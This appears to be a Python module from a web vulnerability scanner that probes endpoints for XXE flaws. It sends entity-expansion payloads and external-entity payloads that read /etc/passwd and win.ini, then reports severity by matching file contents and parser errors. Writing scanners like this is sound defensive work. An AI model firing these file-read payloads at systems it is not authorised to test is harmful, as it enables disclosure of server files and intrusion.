"""
XML External Entity (XXE) Tester Module for Nyxel.

Finds endpoints that accept an XML request body and checks how their XML
parser treats a DOCTYPE:

  1. Entity expansion: two internal entities whose values are only
     adjacent after expansion (&a;&b; -> "<a-value><b-value>"). The joined
     string never appears in the request, so an endpoint that merely echoes
     the body can't produce it. Proves DTD processing is on, which allows
     entity-expansion denial of service ("billion laughs") and is the
     precondition for XXE. Reported Medium.
  2. External entity file read: an entity pointing at file:///etc/passwd
     (and C:/Windows/win.ini). File content in the response is in-band XXE,
     reported Critical: arbitrary file read, usually SSRF too.
  3. External entity error disclosure: the parser's error names the file it
     tried to load. Shows external entities are resolved even when the
     content isn't returned. Reported High.

Blind (out-of-band) XXE needs a callback listener and is out of scope.
"""

import os
import random
import string
import sys
from urllib.parse import urlparse

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms

XML_CONTENT_TYPES = ("application/xml", "text/xml")

# (file URI, signatures proving its content came back)
FILE_TARGETS = [
    ("file:///etc/passwd", ("root:x:0:0:", "root:*:0:0:", "daemon:x:1:")),
    ("file:///c:/windows/win.ini", ("[fonts]", "for 16-bit app support")),
]

EXTERNAL_ENTITY_ERRORS = (
    "failed to load external entity",
    "external entity",
    "could not resolve entity",
    "systemid",
    "java.io.filenotfoundexception",
    "no such file or directory",
)


def _token(rng: random.Random, n=6):
    return "".join(rng.choice(string.ascii_lowercase) for _ in range(n))


class XXETesterModule(BaseModule):
    """Module: XML External Entity Tester."""

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("xxe_timeout", 10)
        self.session = self.get_http_session()
        self._rng = random.Random()

    @property
    def display_name(self):
        return "XXE Tester"

    def _post_xml(self, url, body, content_type):
        headers = {"Content-Type": content_type}
        resp = self.session.post(url, data=body.encode("utf-8"), headers=headers,
                                 timeout=self.req_timeout, verify=False)
        req = {"url": url, "method": "POST", "headers": {**dict(self.session.headers), **headers}, "data": body}
        return resp, req

    def _accepts_xml(self, url):
        """(content type, baseline response text) for an endpoint that takes
        an XML body, or None. One that 404s/405s/415s a well-formed XML
        document isn't one."""
        for ct in XML_CONTENT_TYPES:
            try:
                resp, _ = self._post_xml(url, '<?xml version="1.0"?><nyxel><probe>1</probe></nyxel>', ct)
            except requests.RequestException:
                return None
            if resp.status_code not in (404, 405, 415, 501):
                return ct, resp.text.lower()
        return None

    def _check_expansion(self, url, ct):
        a, b = _token(self._rng), _token(self._rng)
        body = (f'<?xml version="1.0"?><!DOCTYPE nyxel [<!ENTITY na "{a}"><!ENTITY nb "{b}">]>'
                f"<nyxel><probe>&na;&nb;</probe></nyxel>")
        try:
            resp, req = self._post_xml(url, body, ct)
        except requests.RequestException:
            return None
        if a + b in resp.text:
            return req
        return None

    def _check_external(self, url, ct, baseline_lower):
        for uri, signatures in FILE_TARGETS:
            body = (f'<?xml version="1.0"?><!DOCTYPE nyxel [<!ENTITY nx SYSTEM "{uri}">]>'
                    f"<nyxel><probe>&nx;</probe></nyxel>")
            try:
                resp, req = self._post_xml(url, body, ct)
            except requests.RequestException:
                continue
            text = resp.text
            if any(sig in text for sig in signatures):
                return ("read", uri, req)
            lower = text.lower()
            path = urlparse(uri).path.lower()
            # The page must newly show a load error that names our file; an
            # endpoint echoing the request body shows the path but no error.
            new_errors = [e for e in EXTERNAL_ENTITY_ERRORS if e in lower and e not in baseline_lower]
            if path and path in lower and new_errors:
                return ("error", uri, req)
        return None

    def _candidate_urls(self):
        urls = [self.target]
        for page in self.config.get("crawled_pages_list", []):
            if isinstance(page, dict) and page.get("url") and page["url"] not in urls:
                urls.append(page["url"])
        # Forms that POST are the likeliest XML consumers beyond API routes.
        for url in list(urls):
            for form in discover_forms(self.session, url, timeout=self.req_timeout):
                if form["method"] == "POST" and form["action"] not in urls:
                    urls.append(form["action"])
        return urls

    def run(self):
        print(f"    [XXE Tester] Starting XML external entity tests on {self.target}...")
        urls = self._candidate_urls()
        print(f"    [XXE Tester] Checking {len(urls)} endpoint(s) for XML handling.")

        findings = []
        for url in urls:
            accepted = self._accepts_xml(url)
            if not accepted:
                continue
            ct, baseline_lower = accepted
            external = self._check_external(url, ct, baseline_lower)
            if external:
                kind, uri, req = external
                if kind == "read":
                    findings.append({"type": "file_read", "url": url, "file": uri})
                    self.log_poc_event(
                        "XXE_File_Read", req,
                        f"XML external entity read {uri} from the server at {url} (content returned in the response)",
                        severity="Critical")
                else:
                    findings.append({"type": "external_entity_error", "url": url, "file": uri})
                    self.log_poc_event(
                        "XXE_External_Entity", req,
                        f"XML parser at {url} tried to load external entity {uri} (path shown in its error)",
                        severity="High")
                continue
            expansion = self._check_expansion(url, ct)
            if expansion:
                findings.append({"type": "entity_expansion", "url": url})
                self.log_poc_event(
                    "XML_Entity_Expansion", expansion,
                    f"XML parser at {url} expands DTD entities (internal entities resolved in the response)",
                    severity="Medium")

        self.session.close()
        self.results = {
            "findings": findings,
            "vulnerable": bool(findings),
            "summary": (f"Found {len(findings)} XML parser issue(s)" if findings
                        else "No XXE or entity-expansion issues detected"),
        }
        return self.results
